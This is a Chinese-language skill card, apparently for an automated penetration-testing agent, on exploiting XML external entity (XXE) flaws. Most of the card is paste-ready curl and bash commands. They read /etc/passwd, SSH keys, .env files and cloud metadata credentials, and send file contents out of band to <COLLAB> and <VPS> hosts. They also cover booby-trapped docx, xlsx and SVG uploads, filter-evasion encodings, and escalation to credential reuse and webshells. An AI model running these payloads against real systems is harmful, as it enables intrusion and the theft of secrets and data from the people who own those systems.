---
name: xxe
description: >-
  请求体是 XML 或上传的文件里含 XML 时用这张。触发：`Content-Type: application/xml` / `text/xml`、
  SOAP 的 `<soapenv:Envelope>`、SVG 头像上传、docx/xlsx/pptx 导入、SAML、RSS/ATOM 订阅、
  `?xml=` 参数、报错 `Content is not allowed in prolog` / `SAXParseException` / `DOCTYPE is disallowed`。
  产出：一条读到真实文件的实体 payload（或 OOB 回传记录）+ 解析器类型与是否可读任意路径的结论。
group: inject
chain_stage: ④ 注入面·拿数据与执行
absorbed:
  - xxe-testing（实体矩阵、OOB 参数实体、编码绕过、OOXML 与 SVG 入口）
  - xxe-injection-methodology / xxe-exploitation（解析器指纹与 DOCTYPE 禁令绕过）
version: 1.0.0
---

# XXE（文件读取 / OOB / 文档格式入口）

## 一、触发信号

- 请求侧：`Content-Type: application/xml`、`text/xml`、`application/soap+xml`；body 以 `<?xml` 开头；参数 `?xml=`、`?data=`（值是 XML）；SOAP 动作头 `SOAPAction`。
- 上传侧：SVG 头像/图标、docx/xlsx/pptx 导入导出、`.xml` 配置导入、SAML 元数据、`.gpx`/`.kml`/`.rss`。
- 报错指纹：`Content is not allowed in prolog`、`SAXParseException`、`org.xml.sax.SAXParseException`、`DOCTYPE is disallowed when the feature "http://apache.org/xml/features/disallow-doctype-decl" set to true`、`For security reasons DTD is prohibited in this XML document`（.NET）、`I/O warning : failed to load external entity`（PHP libxml）、`Entity 'xxe' not defined`。
- 行为：上传 xlsx 后报 `XML parse error`、`Premature end of file`；把 `&xxe;` 塞进字段后返回空白或 500。
- 解析器判断（决定读文件这条路走不走得通）：见 §3.7 的文案对照表。

## 二、判据（四档）

| 档 | 门槛 | 记什么 |
|---|---|---|
| `confirmed` | ① 实体回显：响应/错误页/下载回来的文件名里出现 `/etc/passwd` 的 `root:x:0:0` 或 Windows `[fonts]`；② **两个文件都读到**（`/etc/passwd` 与 `/etc/hostname` 或 `win.ini` 与 `boot.ini`），证明读的是任意路径而不是硬编码；③ OOB：`<COLLAB>` 收到带文件内容的请求，且换文件后回传内容随之变 | 入口 + 实体原文 + 读到的文件片段 |
| `unverified` | 只有解析错误（证明解析器读到实体，但被拦/被禁）；OOB 上只有空查询 | 记排除方向 |
| `hint` | 能提交 XML 且无过滤，但没有实体回显也没有 OOB 命中 | 只进台账 |
| `false-positive` | 回显来自我们上传的文件本体（前端/后端把内容反射）；`500` 与换一个无害 `<!DOCTYPE x [<!ENTITY a "b">]>` 完全一样；SYSTEM 被 WAF 整段替换 | 记排除原因 |

## 三、可直接粘贴的命令

### 3.1 基线（先确认真解析 XML）

```bash
curl -s -m 20 -X POST '<TARGET>/api/import' -H 'Content-Type: application/xml' \
  --data-binary '<?xml version="1.0"?><r><a>1</a></r>' -w '\n%{http_code} %{size_download}\n'
```

### 3.2 文件读取（Linux / Windows 两套，回显位置逐个找）

```bash
cat > /tmp/x1.xml <<'XML'
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE r [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<r><a>&xxe;</a></r>
XML
curl -s -m 20 -X POST '<TARGET>/api/import' -H 'Content-Type: application/xml' --data-binary @/tmp/x1.xml
sed 's#file:///etc/passwd#file:///etc/hostname#' /tmp/x1.xml > /tmp/x1b.xml
curl -s -m 20 -X POST '<TARGET>/api/import' -H 'Content-Type: application/xml' --data-binary @/tmp/x1b.xml
sed 's#file:///etc/passwd#file:///c:/windows/win.ini#' /tmp/x1.xml > /tmp/x2.xml
curl -s -m 20 -X POST '<TARGET>/api/import' -H 'Content-Type: application/xml' --data-binary @/tmp/x2.xml
# 高价值目标文件（按环境挑）
for f in /etc/hostname /etc/hosts /proc/self/environ /proc/self/cmdline /root/.ssh/id_rsa /app/config.py /var/www/html/.env /usr/local/tomcat/conf/tomcat-users.xml; do
  sed "s#file:///etc/passwd#file://$f#" /tmp/x1.xml > /tmp/xf.xml
  printf '%-50s ' "$f"
  curl -s -o /dev/null -m 15 -w '%{http_code} %{size_download}\n' -X POST '<TARGET>/api/import' -H 'Content-Type: application/xml' --data-binary @/tmp/xf.xml
done
```

### 3.3 XXE → SSRF（拿它探内网与云 metadata）

```bash
for u in 'http://127.0.0.1:6379/' 'http://169.254.169.254/latest/meta-data/iam/security-credentials/' 'http://127.0.0.1:9200/_cat/indices'; do
  sed "s#file:///etc/passwd#$u#" /tmp/x1.xml > /tmp/xf.xml
  printf '%-68s ' "$u"; curl -s -o /dev/null -m 25 -w '%{http_code} %{size_download}\n' -X POST '<TARGET>/api/import' -H 'Content-Type: application/xml' --data-binary @/tmp/xf.xml
done
```

### 3.4 盲 XXE（OOB 参数实体，无回显时唯一解）

```bash
mkdir -p /var/www && cat > /var/www/p.dtd <<'DTD'
<!ENTITY % f SYSTEM "file:///etc/passwd">
<!ENTITY % dtd "<!ENTITY send SYSTEM 'http://<COLLAB>/?d=%f;'>">
%dtd;
DTD
cat > /tmp/oob.xml <<'XML'
<?xml version="1.0"?>
<!DOCTYPE r [
 <!ENTITY % p SYSTEM "http://<VPS>/p.dtd">
 %p;
]>
<r>&send;</r>
XML
python3 -m http.server 80 --directory /var/www &
interactsh-client -v -o runs/oob-xxe.log
curl -s -m 25 -X POST '<TARGET>/api/import' -H 'Content-Type: application/xml' --data-binary @/tmp/oob.xml
# 文件太长时只带第一行（避免 URL 过长被截断）
sed -i 's#<!ENTITY % f SYSTEM "file:///etc/passwd">#<!ENTITY % f SYSTEM "php://filter/read=convert.base64-encode/resource=/etc/passwd">#' /var/www/p.dtd
```

### 3.5 docx / xlsx / pptx（OOXML 入口，改内部 XML 再压回去）

```bash
mkdir -p /tmp/ox && cd /tmp/ox && unzip -o /tmp/src.docx >/dev/null
printf '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><r>&xxe;</r>' > word/document.xml
zip -r /tmp/evil.docx . -x '.*' >/dev/null && curl -s -m 30 -F 'file=@/tmp/evil.docx' '<TARGET>/api/doc/import'
# xlsx：同上，只把 p 换成 xl/sharedStrings.xml（pptx 用 ppt/slides/slide1.xml）
mkdir -p /tmp/oxl && cd /tmp/oxl && unzip -o /tmp/src.xlsx >/dev/null && \
  printf '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/hostname">]><r>&x;</r>' > xl/sharedStrings.xml && \
  zip -r /tmp/evil.xlsx . -x '.*' >/dev/null && curl -s -m 30 -F 'file=@/tmp/evil.xlsx' '<TARGET>/api/excel/import'
```

### 3.6 SVG 上传（回显常出现在渲染后的图片/预览里）

```bash
cat > /tmp/x.svg <<'SVG'
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE svg [ <!ENTITY xxe SYSTEM "file:///etc/hostname"> ]>
<svg xmlns="http://www.w3.org/2000/svg" width="300" height="100">
  <text x="0" y="40" font-size="12">&xxe;</text>
</svg>
SVG
curl -s -m 30 -F 'file=@/tmp/x.svg;type=image/svg+xml' '<TARGET>/api/avatar/upload'
curl -s '<TARGET>/uploads/avatar/<NAME>.svg' | head -20      # 渲染回显
```

### 3.7 解析器指纹（决定读文件是否可行）

| 报错/行为 | 解析器 | 结论 |
|---|---|---|
| `Entity 'xxe' not defined` | libxml2（PHP/Python） | 实体没被解析，看是否禁了 `LIBXML_NOENT` |
| `I/O warning : failed to load external entity` | PHP libxml | 解析器尝试了外部实体 → 有戏 |
| `DOCTYPE is disallowed when the feature "...disallow-doctype-decl" set to true` | Java（Xerces/POI） | 这条路径禁了 DOCTYPE，换入口（SVG/SOAP/SAML） |
| `For security reasons DTD is prohibited` | .NET `XmlReader` | 同上，找没设 `DtdProcessing` 的接口 |
| `Content is not allowed in prolog` | 通用 | 我们的 XML 前有杂质（BOM/空格/前置字符） |
| 200 且字段变空 | 解析器吞掉了实体 | 用 OOB 判，别用回显判 |

### 3.8 DOCTYPE 禁令绕过

```bash
# UTF-16 + BOM（按 UTF-8 正则匹配 DOCTYPE 的过滤器会漏）
python3 -c "d=open('/tmp/x1.xml','rb').read().decode('utf-8');open('/tmp/x1u16.xml','wb').write(b'\xff\xfe'+d.encode('utf-16-le'))"
curl -s -m 20 -X POST '<TARGET>/api/import' -H 'Content-Type: application/xml' --data-binary @/tmp/x1u16.xml
# 关键字大小写 / 空白变体（有的 WAF 只匹配大写）
sed 's#<!DOCTYPE#<!DocType#; s#<!ENTITY#<!EnTiTy#' /tmp/x1.xml > /tmp/x1c.xml
curl -s -m 20 -X POST '<TARGET>/api/import' -H 'Content-Type: application/xml' --data-binary @/tmp/x1c.xml
# 参数实体在外层 DTD 组装（避开 '<!ENTITY %' 过滤）：用 §3.4 的结构，本地只留 `<!ENTITY % p SYSTEM "http://<VPS>/p.dtd"> %p;`
```

## 四、升级路径

| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| 读到 `.env`/`config`/`id_rsa` | 凭据复用、SSH 直连 | `credential-attack`、`host-post-exploit` |
| XXE→SSRF 通内网 | 打 Redis/ES/Docker/metadata | `unauth-exploit`、`cloud-metadata` |
| OOB 通道已通 | 分批带出大文件 | `oob-verify` |
| OOXML 入口可写回服务器 | 结合 zip 路径穿越写马 | `upload-to-execution-lastmile` |
| SOAP + .NET/Java 服务 | 反序列化与鉴权绕过 | `deserialization-other` / `deserialization-java` |
| 只有解析报错 | 记 `unverified` | `vuln-scan` |

## 五、常见假阴性（判成"没有 XXE"最亏的几条）

1. **只打 `/etc/passwd`**：容器里可能没有特权行或文件被裁剪，回显空就判死；同时打 `/etc/hostname`、`/etc/hosts`、`/proc/self/environ`、`/app/config.py`。
2. **回显位置找错**：XXE 结果常在错误页、`<error>` 节点、"导入失败记录"里；不想找就上 OOB（§3.4），别用回显依赖。
3. **`<!DOCTYPE` 被拦就判"不支持"**：换 SVG/SOAP/OOXML 入口、UTF-16 编码、外层 DTD 组装三条路，任一条通即可。
4. **只测 POST 的 XML**：GET 的 `?xml=`、`text/xml`、以及 form 里值为 XML 的字段都要试。
5. **内联实体能回显就以为成功**：`<!ENTITY xxe "abc">` 只证明实体展开，不证明外部访问；判据必须是 `SYSTEM "file://..."` 或 OOB。
6. **文件太大被截断当成"读不到"**：`/etc/passwd` 前面就有 `root:x:0:0`，看开头；大文件改 `php://filter/...base64-encode` 分段读。

## 六、清理与留痕

- 删除上传成功的恶意 docx/xlsx/svg/phar 样本，以及导入失败被保留的临时文件（`/tmp/ox*`、`/tmp/evil.*`、上传目录里的 `*.svg`）。
- 停 `<VPS>` 上的 `python3 -m http.server` 与 `interactsh`；`pkill -f 'http.server 80'`；撤掉临时托管的 `p.dtd`。
- 留痕 `runs/<ts>-xxe-<host>.md`：入口（URL + Content-Type）、实体原文、解析器类型与判据文案、读到的文件与首行片段、`<COLLAB>` record 时间与来源 IP、可读/不可读的结论。

## 七、与相邻卡的分工

本卡负责"XML 外部实体"这条链。SSRF 的通用探测（非 XML 入口、图片 URL 拉取）归 `ssrf-server-side-request-forgery`；上传型 OOXML 的 zip 穿越/写文件归 `upload-to-execution-lastmile`；SOAP 里的 Java 反序列化归 `deserialization-java`，.NET ViewState/`BinaryFormatter` 归 `deserialization-other`；只判有没有洞归 `vuln-scan`。
